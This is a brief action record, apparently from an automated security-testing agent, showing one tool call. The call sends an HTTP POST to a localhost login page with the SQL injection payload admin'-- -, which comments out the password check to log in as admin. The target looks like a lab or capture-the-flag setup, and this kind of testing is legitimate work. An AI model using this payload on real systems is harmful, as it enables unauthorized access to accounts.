# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, login.php has no keyword filter (confirmed), try admin'-- - which is MySQL comment with trailing dash to bypass password check entirely","directly_call_identifier":"sqli_login_bypass_comment_dash","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin'-- -\u0026password=x","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/login.php"}}
```

